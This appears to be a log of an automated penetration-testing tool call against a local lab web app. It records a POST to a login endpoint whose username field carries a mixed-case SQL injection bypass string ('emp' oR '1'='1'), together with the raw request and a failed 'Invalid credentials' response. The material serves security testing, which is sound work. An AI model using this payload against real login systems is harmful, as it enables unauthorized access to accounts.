# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: login_sqli_case_bypass
- **Call ID**: 3JTjRuQw1aq9RSduB8wnOoXcpu9

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=emp%27%20oR%20%271%27%3D%271&password=emppassword&role=employee
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (330 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 86

username=emp%2527%2520oR%2520%25271%2527%253D%25271&password=emppassword&role=employee
[info] remote 127.0.0.1:5003 is open
[info] dns: 140ns, connect: 164.845µs, server: 5.204411ms, total: 16.546812ms
[info] response: HTTP/1.1 200 OK (body size: 113)
[info] request packet [size:330] saved to /home/djx/yakit-projects/temp/http-request-2717384772.txt
[info] response packet [size:279] saved to /home/djx/yakit-projects/temp/http-response-663084713.txt
[info] response packet (279 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 00:39:07 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
